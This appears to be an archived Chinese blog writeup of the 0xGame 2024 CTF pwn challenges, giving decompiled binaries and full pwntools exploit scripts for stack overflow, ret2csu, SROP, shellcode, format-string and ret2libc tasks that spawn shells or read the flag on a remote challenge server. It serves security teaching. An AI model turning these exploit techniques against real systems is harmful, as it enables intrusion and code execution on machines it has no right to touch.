---
title: 0xGame 2024 Pwn Writeup
author: X1r0z
blog_name: X1r0z Blog
blog_url: https://exp10it.io/
source_url: https://exp10it.io/posts/0xgame-2024-pwn-writeup
published_at: '2024-11-06'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Pwn
- Shellcode
- Stack Pivoting
- Format String
- ROP
summary: 0xGame 2024 Pwn Writeup
license: 版权归原作者所有
content_hash: sha256:4e4c87ecd1bd03563e40db3c83d951aec2eb1a8acf8ca887ac35642651fe70c0
---

> **原文标题**：0xGame 2024 Pwn Writeup
> **作者 / 博客**：X1r0z（[X1r0z Blog](https://exp10it.io/)）
> **原文链接**：<https://exp10it.io/posts/0xgame-2024-pwn-writeup>
> **发布日期**：2024-11-06 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Table of contents

Open Table of contents

- [Week 1](#week-1)
  - [test your nc](#test-your-nc)
  - [test your pwntools](#test-your-pwntools)
  - [stack overflow](#stack-overflow)
  - [positive](#positive)
  - [find_me](#find_me)
  - [where_is_my_binsh](#where_is_my_binsh)
  - [ret2csu](#ret2csu)
- [Week 2](#week-2)
  - [SROP](#srop)
  - [Shellcode-lv0](#shellcode-lv0)
  - [Shellcode-lv1](#shellcode-lv1)
  - [Syscall playground](#syscall-playground)
  - [boom](#boom)
  - [ez_format](#ez_format)
  - [fmt2shellcode](#fmt2shellcode)
  - [ret2libc](#ret2libc)
- [Week 3](#week-3)
  - [where_is_my_stack](#where_is_my_stack)
  - [Shellcode-lv2](#shellcode-lv2)
  - [fmt2orw](#fmt2orw)
- [Week 4](#week-4)
  - [UAF](#uaf)

## Week 1

### test your nc

没啥好说的, nc 直接连就行

### test your pwntools

pwntools 计算题

```python
from pwn import *

context.log_level = 'debug'

r = remote('47.97.58.52', 40010)

for _ in range(100):
    r.recvuntil(b'====\n')
    expr = r.recvuntil(b'=', drop=True)
    ans = eval(expr)
    r.sendline(str(ans).encode())

r.interactive()
```

### stack overflow

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_1/stack_overflow/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char s[32]; // [rsp+0h] [rbp-20h] BYREF

  init(argc, argv, envp);
  signal(11, getflag);
  puts("Alice has made a new doll.");
  puts("What name do you want to give her:");
  gets(s);
  if ( strlen(s) <= 0x27 )
    puts("She may like a longer name.");
  return 0;
}
```

简单栈溢出, ret2text

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']

# p = process('./pwn')
p = remote('47.97.58.52', 40001)

ret = 0x4012C2
payload = b'a' * 40 + p64(ret)

p.sendline(payload)
p.interactive()
```

### positive

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_1/positive/pwn'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _BYTE v4[40]; // [rsp+0h] [rbp-30h] BYREF
  char buf[4]; // [rsp+28h] [rbp-8h] BYREF
  size_t nbytes; // [rsp+2Ch] [rbp-4h]

  init(argc, argv, envp);
  puts("The new doll can walk now!");
  puts("How many steps do you wang her to walk:");
  read(0, buf, 4uLL);
  LODWORD(nbytes) = atoi(buf);
  if ( (int)nbytes > 16 )
  {
    puts("She's just a child .She can't walk too long!");
    exit(0);
  }
  puts("And you can set to leave something while she's walking:");
  read(0, v4, (unsigned int)nbytes);
  return 0;
}
```

和上题一样也是 ret2text

这里读入的 nbytes 在判断的时候用的是 int, 后续 read 时反而是用了 unsigned init, 存在整数溢出漏洞, 因此先输入 -1 就行

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn')
p = remote('47.97.58.52', 40002)

p.sendlineafter(b'walk:\n', b'-1')

ret = 0x40126f
payload = b'a' * 0x38 + p64(ret)

p.sendlineafter(b'walking:\n', payload)
p.interactive()
```

### find_me

main

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+Ch] [rbp-14h]
  unsigned int seed; // [rsp+10h] [rbp-10h]
  int i; // [rsp+1Ch] [rbp-4h]

  init(argc, argv, envp);
  seed = time(0LL);
  puts("Can you find THE DOLL among so many similar dolls ?");
  srand(seed);
  v4 = rand() % 100;
  for ( i = 0; i < v4; ++i )
    open("/fake_flag", 0);
  open("/flag", 0);
  puts("Your turn!");
  close(1);
  do_bad();
  return 0;
}
```

do_bad

```c
void do_bad()
{
  int num; // eax
  int v1; // eax
  int v2; // eax
  int i; // [rsp+Ch] [rbp-4h]

  for ( i = 0; i <= 1; ++i )
  {
    num = read_num();
    if ( num )
    {
      if ( num == 1 )
      {
        v2 = read_num();
        write(v2, &what, 0x50uLL);
      }
    }
    else
    {
      v1 = read_num();
      read(v1, &what, 0x50uLL);
    }
  }
}
```

程序会随机 open 一些假的 /fake_flag, 然后 open 真的 /flag, 注意此时的 flag 并没有 close 因此 fd (File Descriptor) 还是存在的

然后 do_bad 函数给了你两次调用 read 和 write 的机会

首先这里用了以当前时间为种子的伪随机数, 存在被预测的风险, 利用 ctypes 库可以在 Python 中调用 C 语言函数

然后后续通过 read 将真正的 flag 读入, 再通过 write 写入 stderr (注意 stdout 被程序 close 了 `close(1)`)

```python
from pwn import *
import ctypes
import time

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn_patch')
p = remote('47.97.58.52', 40003)

lib = ctypes.cdll.LoadLibrary('./libc.so.6')
seed = lib.time(0)
lib.srand(seed)
v = lib.rand() % 100

fd = 3 + v

p.recvuntil(b'Your turn!\n')
p.sendline(b'0')
time.sleep(0.1)

p.sendline(str(fd).encode())
time.sleep(0.1)

p.sendline(b'1')
time.sleep(0.1)

p.sendline(b'2') # stderr
time.sleep(0.1)

p.interactive()
```

程序启动时默认会有三个 fd: 0 1 2, 分别对应 stdin stdout stderr, 因此后续通过 open 打开的其它文件, fd 是从 3 开始的

### where_is_my_binsh

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_1/where_is_my_binsh/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _BYTE buf[16]; // [rsp+0h] [rbp-10h] BYREF

  init(argc, argv, envp);
  puts("Thers's no more THAT THING in doll house.");
  puts("If you want it ,then you have to create it:");
  read(0, &something, 0x10uLL);
  puts("Do you find what you want now ?");
  read(0, buf, 0x40uLL);
  return 0;
}
```

存在后门函数, 但是没有了 `/bin/sh`, something 位于 bss 段

![image-20241105200642162](./images/01.webp)

![image-20241105200610141](./images/02.webp)

因此可以将 `/bin/sh` 写入 bss 段, 然后找一个 `pop rdi ; ret` 的 gadget, 最后 `call _system` 即可

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn')
p = remote('47.97.58.52', 40004)

system_call = 0x401237
pop_rdi_ret = 0x401323
bss_addr = 0x404090

payload = flat([
    b'a' * 0x18,
    pop_rdi_ret,
    bss_addr,
    system_call
])

p.recvuntil(b'it:\n')
p.sendline(b'/bin/sh')

p.recvuntil(b'now ?\n')
p.sendline(payload)

p.interactive()
```

### ret2csu

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_1/ret2csu/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

main

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[16]; // [rsp+0h] [rbp-10h] BYREF

  init(argc, argv, envp);
  write(1, "It's night now.\n", 0x11uLL);
  write(1, "The little doll is tired, say goodnight to her~\n", 0x31uLL);
  read(0, &something, 0x10uLL);
  write(1, "She looks like she's asleep.\n", 0x1EuLL);
  write(1, "What else do you want to do?\n", 0x1EuLL);
  read(0, buf, 0x60uLL);
  if ( strlen(buf) > 0x10 )
  {
    write(1, "Take easy. Don't wake her up. Let's go.\n", 0x29uLL);
    exit(0);
  }
  write(1, "Her sleeping face is lovely, right? Time to go.\n", 0x31uLL);
  return 0;
}
```

![image-20241105201012829](./images/03.webp)

<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/#ret2csu>

后门函数给了一个 execve, 但是用 ROPgadget/ropper 找不到传递 rdx 的 gadget

这道题的思路是 ret2csu, `__libc_csu_init` 是用来对 libc 进行初始化操作的, 一般情况下只要是用到了 libc 的程序基本上都有这个函数, 因此它也是 x64 下一个很通用的 gadget

ret2csu 按我的理解就是一种可以控制 rdi rsi rdx 等一些寄存器的手段 (x64 调用约定), 当程序中找不到合适的 gadget 时, 便会使用 ret2csu

![image-20241105201823153](./images/04.webp)

loc_4013A0 部分为 gadget 2, loc_4013B6 部分为 gadget 1

用 gadget 1 可以控制 rbx rbp r12 r13 r14 r15 这几个寄存器, 然后通过 ret (结合 ROP) 可以继续跳转到 gadget 2

在 gadget 2 中又可以控制 rdx rsi edi (虽然 edi 大小只有 32 位, 但其实大部分参数高 32 位都是 0, 因此可以近似的认为控制 rdi)

同时注意 gadget 2 中会调用一次 call, 即 `call [r15+rbx*8]`, 因此控制好 r15 和 rbx 就可以跳转到程序的其它部分

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn')
p = remote('47.97.58.52', 40005)

# rdi = /bin/sh
# rsi = 0, rdx = 0
call_execve = 0x40126d
bss_binsh = 0x404090
bss_execve = bss_binsh + 8

csu_gadget_1 = 0x4013ba
csu_gadget_2 = 0x4013a0

# rbx + 1 = rbp

payload = flat([
    b'aaaaaaa\0',
    b'a' * 0x10,
    csu_gadget_1,
    0, # rbx
    1, # rbp
    bss_binsh, # r12 -> edi
    0, # r13 -> rsi
    0, # r14 -> rdx
    bss_execve, # r15
    csu_gadget_2,
])

p.recvuntil(b'her~\n')
p.send(b'/bin/sh\0' + p64(call_execve))

p.recvuntil(b'do?\n')
p.sendline(payload)

p.interactive()
```

exp 先将 `/bin/sh` 和 call execve 的地址写入 bss 段, 然后通过 ret2csu 控制 edi, rsi, rdx 寄存器, 最后在 gadget 2 部分调用 call, 跳转到 execve 实现 RCE

## Week 2

### SROP

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_2/srop/pwn'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
```

```c
signed __int64 sub_401021()
{
  signed __int64 v0; // rax
  signed __int64 v1; // rax
  size_t v2; // rbp
  char v4[80]; // [rsp+0h] [rbp-50h] BYREF

  v0 = sys_write(1u, buf, 7uLL);
  v1 = sys_read(0, v4, 0x400uLL);
  v2 = -1LL;
  do
    ++v2;
  while ( v4[v2] );
  return sys_write(1u, v4, v2);
}
```

![image-20241105203017732](./images/05.webp)

程序只有很小一段, 考点是 SROP (Sigreturn Oriented Programming)

<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/srop/>

简单来说当栈溢出的空间足够大时, 可以利用 sigreturn syscall 恢复所有寄存器的状态 (通过存储在用户态栈上的 Signal Frame, 长度为 248), 通过多个 Signal Frame 可以实现类似 ROP Chain 的效果, 因此被叫做 SROP

CTF Wiki 里对于 SROP 的例题, 其 exp 构造是非常精巧的, 而这道题相对来说会更简单一些, 不需要泄露任何地址

ROPgadget/ropper 找不到任何能控制 rax 的 gadget, 因此这里对于 rax 的控制就需要用到 sys_write, 该函数会将写入的字符数量 (`\x00` 之前) 返回, 而众所周知函数的返回值就使用 rax 传递的

因此通过控制字符串的数量, 就可以控制 rax, 进而调用 sigreturn syscall

```python
from pwn import *
from time import sleep

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn')
p = remote('47.97.58.52', 42011)

syscall_ret = 0x040100a
buf = 0x403000 - 0x200
main_addr = 0x401021

read_frame = SigreturnFrame()
read_frame.rax = 0
read_frame.rdi = 0
read_frame.rsi = buf
read_frame.rdx = 8
read_frame.rsp = buf
read_frame.rip = syscall_ret

payload = flat([
    b'a' * 15 + b'\x00',
    b'b' * 64,
    syscall_ret,
    read_frame
])

p.sendlineafter(b'> ', payload)
sleep(0.1)

p.send(p64(main_addr))
sleep(0.1)

execve_frame = SigreturnFrame()
execve_frame.rax = 59
execve_frame.rdi = 0x402f08 # gdb
execve_frame.rsi = 0x0
execve_frame.rsp = buf
execve_frame.rip = syscall_ret

payload = flat([
    b'a' * 15 + b'\x00',
    b'b' * 64,
    syscall_ret,
    execve_frame,
    b'/bin/sh\x00',
])

p.sendafter(b'> ', payload)
sleep(0.1)

p.interactive()
```

这里需要构造两个 SigreturnFrame

第一个 SigreturnFrame 用于调用 read syscall 将后续的 payload 存入 data 段的 buf, 同时修改了 rsp 和 rip, rsp 指向 buf 实现类似栈迁移的效果, rip 控制 sigreturn 完成后执行的下一个指令

read 调用后会将 main 函数的地址存入 buf 上, 后续 ret 时便会重新执行一遍 main 的流程

第二个 SigreturnFrame 用于调用 execve syscall, 因为已经进行了栈迁移, 所以栈地址是已知的, 进而就可以知道传入 payload 的 `/bin/sh` 的栈地址 (可用 gdb 调试), 即 rdi, 后续再控制其它几个寄存器就行

![image-20241105204806417](./images/06.webp)

### Shellcode-lv0

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v3; // eax
  int i; // [rsp+Ch] [rbp-14h]
  char *buf; // [rsp+10h] [rbp-10h]

  bufinit(argc, argv, envp);
  buf = (char *)mmap((void *)0x20240000, 0x1000uLL, 7, 34, -1, 0LL);
  printf("Show me what you want to run: ");
  read(0, buf, 0x100uLL);
  for ( i = 0; i <= 255; ++i )
    ;
  puts("Well Im kinda lazy, so I'll randomly drop some work......");
  v3 = rand();
  ((void (*)(void))&buf[v3 % 256])();
  return 0;
}
```

程序会将传入的内容当作 shellcode 执行, 但是会随机的将 buf 的前几段丢弃

可以在 shellcode 前面加入一大段的 nop, 这样即使丢弃了也只是 nop 的部分, 最终仍然能确保 CPU 会滑行到 shellcode 的位置

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn')
p = remote('47.97.58.52', 42012)

payload = asm(shellcraft.sh()).rjust(0x100, b'\x90') # nop

p.recvuntil(b': ')
p.sendline(payload)

p.interactive()
```

### Shellcode-lv1

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v3; // eax
  int i; // [rsp+Ch] [rbp-14h]
  char *buf; // [rsp+10h] [rbp-10h]

  bufinit(argc, argv, envp);
  buf = (char *)mmap((void *)0x20240000, 0x1000uLL, 7, 34, -1, 0LL);
  printf("Show me what you want to run: ");
  read(0, buf, 0x100uLL);
  for ( i = 0; i <= 255; ++i )
    ;
  puts("Well Im kinda lazy, so I'll randomly drop some work......");
  sandbox();
  puts("Also, no exec for you this time!");
  v3 = rand();
  ((void (*)(void))&buf[v3 % 256])();
  return 0;
}
```

和上一题类似, 但是把 exec 系列的 syscall 给禁止了

解决办法是 orw, 即 open read write 一套流程走过去把 flag 输出

```python
from re import I
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn')
p = remote('47.97.58.52', 42013)

# shellcode = shellcraft.open('/flag') + shellcraft.read('rax', 'rsp', 0x100) + shellcraft.write(1, 'rsp', 0x100)
shellcode = shellcraft.cat('/flag')

payload = asm(shellcode).rjust(0x100, b'\x91') # xchg ecx, eax

p.recvuntil(b': ')
p.send(payload) # not sendline

p.interactive()
```

看 writeup 说是把 nop ban 了但好像没有? 不过换成其它的指令也没有影响, 例如 `xchg ecx, eax`

同时 shellcraft 除了 open read write 以外还有个 cat, 功能等同于 orw

最后发送 shellcode 的时候不要用 sendline, 不然会有奇怪的问题

### Syscall playground

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  int v3; // [rsp+8h] [rbp-58h] BYREF
  int v4; // [rsp+Ch] [rbp-54h] BYREF
  unsigned int v5; // [rsp+10h] [rbp-50h] BYREF
  signed int i; // [rsp+14h] [rbp-4Ch]
  int v7; // [rsp+18h] [rbp-48h]
  int avail_buffer; // [rsp+1Ch] [rbp-44h]
  __int64 s; // [rsp+20h] [rbp-40h] BYREF
  __int64 v10; // [rsp+28h] [rbp-38h]
  __int64 v11; // [rsp+30h] [rbp-30h]
  __int64 v12; // [rsp+38h] [rbp-28h]
  __int64 v13; // [rsp+40h] [rbp-20h]
  __int64 v14; // [rsp+48h] [rbp-18h]
  unsigned __int64 v15; // [rsp+58h] [rbp-8h]

  v15 = __readfsqword(0x28u);
  bufinit(argc, argv, envp);
  while ( 1 )
  {
    puts("1. Prepare a buffer");
    puts("2. Recycle a buffer");
    puts("3. Initiate a syscall with glibc wrapper");
    printf("Your choice: ");
    __isoc99_scanf("%d", &v3);
    if ( v3 == 3 )
    {
      puts("Now I will initiate a syscall with glibc wrapper");
      printf("Which syscall do you want to call: ");
      __isoc99_scanf("%d", &v4);
      printf("Input the arguments count: ");
      __isoc99_scanf("%d", &v5);
      s = 0LL;
      v10 = 0LL;
      v11 = 0LL;
      v12 = 0LL;
      v13 = 0LL;
      v14 = 0LL;
      memset(&s, 0, 0x30uLL);
      for ( i = 0; i < (int)v5; ++i )
      {
        printf("Input the argument %d: ", i);
        __isoc99_scanf("%llu", &s + i);
      }
      printf("Initating syscall %d with %d arguments\n", v4, v5);
      v7 = syscall(v4, s, v10, v11, v12, v13, v14);
      printf("Syscall returned with code %d\n", v7);
LABEL_18:
      puts("Invalid choice");
    }
    else
    {
      if ( v3 > 3 )
        goto LABEL_18;
      if ( v3 == 1 )
      {
        avail_buffer = find_avail_buffer();
        if ( avail_buffer == -1 )
        {
          puts("No available buffer");
        }
        else
        {
          buffers[avail_buffer] = malloc(0x400uLL);
          printf(
            "Buffer %d is prepared. Size: %d, located at %p\n",
            avail_buffer,
            1024,
            (const void *)buffers[avail_buffer]);
          printf("Input your data: ");
          read(0, (void *)buffers[avail_buffer], 0x400uLL);
          puts("Data is stored");
        }
      }
      else
      {
        if ( v3 != 2 )
          goto LABEL_18;
        printf("Which buffer do you want to recycle: ");
        __isoc99_scanf("%d", &v5);
        if ( v5 <= 5 && buffers[v5] )
        {
          free((void *)buffers[v5]);
          buffers[v5] = 0LL;
          printf("Buffer %d is recycled\n", v5);
        }
        else
        {
          puts("Invalid buffer");
        }
      }
    }
  }
}
```

看起来那么多代码但实际上只是搓了一套调用 syscall 的流程, 直接用 execve 就行

注意需要先申请一段 buffer 存入 `/bin/sh` 字符串, 然后把这个 buffer 的地址当作 syscall 传入的第一个参数

```python
from pwn import *
from time import sleep

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn')
p = remote('47.97.58.52', 42010)

p.sendlineafter(b'choice: ', b'1')
p.recvuntil(b'located at ')

addr = p.recvuntil(b'\n', drop=True)
p.sendafter(b'data: ', b'/bin/sh\0')
sleep(0.1)

p.sendlineafter(b'choice', b'3')
sleep(0.1)

p.sendlineafter(b'call: ', b'59')
sleep(0.1)

p.sendlineafter(b'count: ', b'3')
sleep(0.1)

rsi = b'0'
rdx = b'0'
rdi = str(int(addr, 16)).encode()

for i in [rdi, rsi, rdx]:
    p.sendlineafter(b': ', i)
    sleep(0.1)

p.interactive()
```

### boom

init

```c
unsigned __int64 init()
{
  int fd; // [rsp+0h] [rbp-10h]
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  alarm(0x3Cu);
  fd = open("/dev/random", 0);
  if ( fd < 0 )
  {
    puts("open /dev/random failed");
    exit(1);
  }
  if ( (int)read(fd, secret, 0x30uLL) < 0 )
  {
    puts("read /dev/random failed");
    exit(1);
  }
  return __readfsqword(0x28u) ^ v2;
}
```

main

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[56]; // [rsp+0h] [rbp-40h] BYREF
  unsigned __int64 v5; // [rsp+38h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  init(argc, argv, envp);
  puts("The doll seems to have its own mind.");
  puts("Can you guess what's her thinking?");
  read(0, buf, 0x30uLL);
  if ( strcmp(buf, secret) )
  {
    puts("No no no~");
    puts("You're unable to know her heart yet.");
    exit(1);
  }
  puts("WOW,you can get her!");
  puts("Here's your gift.");
  system("/bin/sh");
  return 0;
}
```

程序会随机生成一个 secret 字符串, 输入的 buf 必须和 secret 相等才能 getshell

但这里用了 strcmp, 因此就会存在 `\x00` 截断的问题, 在生成 secret 时会有 1/256 的概率生成一个以 `\x00` 开头的字符串, 进而绕过 strcmp

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

while True:
    # p = process('./pwn')
    p = remote('47.97.58.52', 42000)

    p.sendafter(b'thinking?', b'\x00' * 0x30)
    p.recvline()
    res = p.recvline()

    print(res)
    if b'WOW' in res:
        break

    # p.kill()
    p.close()

p.interactive()
```

### ez_format

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_2/ez_format/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  char buf[40]; // [rsp+0h] [rbp-30h] BYREF
  unsigned __int64 v4; // [rsp+28h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  init(argc, argv, envp);
  open("/flag", 0);
  read(3, &flag, 0x30uLL);
  close(3);
  puts("We've told her a SECRET.");
  puts("Can you talk to her and get it ?");
  while ( 1 )
  {
    printf("Say something:");
    read(0, buf, 0x20uLL);
    puts("\nShanghai!");
    printf(buf);
    puts("Shanghai!\n");
  }
}
```

patchelf 替换 ld 和 libc

```bash
# 注意指定的 so 前面需要加 ./
patchelf --set-interpreter ./ld-linux-x86-64.so.2 ./pwn
patchelf --replace-needed libc.so.6 ./libc.so.6 ./pwn
```

格式化字符串漏洞, 需要泄露 bss 段上的 flag

程序开启了 PIE, data 段和 code 段都会随机化, 因此需要先泄露 PIE 基址

32 位格式化字符串的参数全部都会从栈上取值, 64 位前五个参数则会先从 rsi rdx r10 r8 r9 取值, 然后再从栈上取

不过这里有个注意点, 当输入的格式化字符串长度不大于 64 位时, 会将字符串直接放到 rdi, 例如这里输入的 `%7$p`

![image-20241105211938276](./images/07.webp)

否则的话, 仍然会将字符串放到栈上, 然后在 rdi 内存一个指向栈上的指针, 例如这里输入的 `aaaabbbb\n`

![image-20241105211357366](./images/08.webp)

因此先输入 `%7$p`, 第七个位置是 `__libc_csu_init` 的地址, 泄露之后可以计算出 PIE 基址

然后输入 `%7$saaaa<bss flag addr>`, 字符串会被分配到栈上, 地址在第七个位置, 进而读到 flag 内容

![image-20241106140556452](./images/09.webp)

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn_patch')
p = remote('47.97.58.52', 42001)
e = ELF('./pwn_patch')

payload = b'%7$p'

p.recvuntil(b':')
p.sendline(payload)
p.recvuntil(b'Shanghai!\n')

lib_csu_init_addr = int(p.recv(14), 16)
print('__libc_csu_init addr', hex(lib_csu_init_addr))

pie_base_addr = lib_csu_init_addr - e.symbols['__libc_csu_init']
bss_flag_addr = pie_base_addr + 0x40c0

print('pie base addr:', hex(pie_base_addr))
print('bss flag addr:', hex(bss_flag_addr))

payload = b'%7$saaaa' + p64(bss_flag_addr)

p.recvuntil(b':')
p.sendline(payload)

p.interactive()
```

### fmt2shellcode

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_2/fmt2shellcode/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[40]; // [rsp+0h] [rbp-30h] BYREF
  unsigned __int64 v5; // [rsp+28h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  init();
  mmap((void *)0x114514000LL, 0x1000uLL, 7, 34, -1, 0LL);
  puts("Try to teach her to do something.");
  while ( 1 )
  {
    printf("Say something:");
    read(0, buf, 0x20uLL);
    if ( !strcmp(buf, "stop") )
      break;
    puts("\nShanghai!");
    printf(buf);
    puts("Shanghai!\n");
  }
  if ( key == 26318864 )
  {
    puts("She understand you and will do what you say!");
    read(0, (void *)0x114514000LL, 0x50uLL);
    MEMORY[0x114514000]();
  }
  puts("Goodbye~");
  return 0;
}
```

格式化字符串漏洞, 需要修改 key 的值, 然后执行 shellcode

思路同上一题, 先泄露 `__libc_csu_init` 计算 PIE 基址, 然后利用 `%hhn` 进行任意地址写, 每次写 1 个字节

```python
from pwn import *
from time import sleep

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn_patch')
p = remote('47.97.58.52', 42002)
e = ELF('./pwn_patch')

def fmt(prev, word, index):
    fmtstr = b''
    if prev < word:
        result = word - prev
        fmtstr = b'%' + str(result).encode() + b'c'
    elif prev == word:
        pass
    else:
        result = 256 + word - prev
        fmtstr = b'%' + str(result).encode() + b'c'

    fmtstr += b'%' + str(index).encode() + b'$hhn'
    return fmtstr

payload = b'%7$p\x00'

p.recvuntil(b':')
p.send(payload)

p.recvuntil(b'Shanghai!\n')
libc_csu_init_addr = int(p.recvuntil('Shanghai', drop=True), 16)
pie_base_addr = libc_csu_init_addr - e.symbols['__libc_csu_init']
key_addr = pie_base_addr + 0x04068

print('__libc_csu_init addr:', hex(libc_csu_init_addr))
print('pie base addr:', hex(pie_base_addr))
print('key addr:', hex(key_addr))

#        0x00114514
target = 0x01919810

for i in range(8):
    payload = fmt(0, (target >> i * 8) & 0xff, 8).ljust(0x10, b'a') # ljust unit must 16 bits
    payload += p64(key_addr + i)

    p.recvuntil(b':')
    p.send(payload)
    sleep(0.1)

p.recvuntil(':')
p.send('stop\0')

p.recvuntil('say!')
p.send(asm(shellcraft.sh()))

p.interactive()
```

这里需要注意, 在进行任意地址写时, 生成的 payload 需要 ljust 到 16 位, 以使得格式化字符串分配在栈上

![image-20241106142611735](./images/10.webp)

### ret2libc

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_2/ret2libc/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
ssize_t vuln()
{
  _BYTE buf[32]; // [rsp+0h] [rbp-20h] BYREF

  puts("Does a dynamic doll need libc ?");
  return read(0, buf, 0x100uLL);
}
```

常规的 ret2libc, 第一次泄露 puts GOT 然后跳回到 main, 第二次构造 ROP 执行 system, 注意 16 字节对齐

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

# p = process('./pwn_patch')
p = remote('47.97.58.52', 42003)

e = ELF('./pwn_patch')
libc = ELF('./libc.so.6')

puts_got = 0x404018
puts_plt = 0x401070

pop_rdi_ret = 0x4012c3
ret = 0x40101a
main_addr = e.symbols['main']

payload = flat([
    b'a' * 0x28,
    pop_rdi_ret,
    puts_got,
    puts_plt,
    main_addr
])

p.recvuntil(b'?\n')
p.sendline(payload)

puts_addr = u64(p.recvuntil(b'\n', drop=True).ljust(0x8, b'\x00'))
libc_base_addr = puts_addr - libc.symbols['puts']

print('leak puts addr:', hex(puts_addr))
print('libc base addr:', hex(libc_base_addr))

system_addr = libc_base_addr + libc.symbols['system']
binsh_addr = libc_base_addr + next(libc.search(b'/bin/sh'))

payload = flat([
    b'a' * 0x28,
    pop_rdi_ret,
    binsh_addr,
    ret,
    system_addr
])

p.recvuntil(b'?\n')
p.sendline(payload)

p.interactive()
```

## Week 3

### where_is_my_stack

```bash
[*] '/home/ubuntu/Pwn/0xGame/week_3/where_is_my_stack/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
ssize_t vuln()
{
  _BYTE buf[32]; // [rsp+0h] [rbp-20h] BYREF

  puts("Every doll has her fixed place,but not stack ~");
  return read(0, buf, 0x30uLL);
}
```

栈溢出但是限制了溢出的长度, 只有 0x30 字节, 因此需要栈迁移 (Stack Pivoting)

栈迁移的原理就是利用 leave 和 ret 指令, 通过 rbp 修改 rsp 指针, 进而将栈转移到其它位置 (例如 data 段或 bss 段)

转移栈之后, 整个栈区的地址就是已知的, 后续构造 ROP 也会更加方便

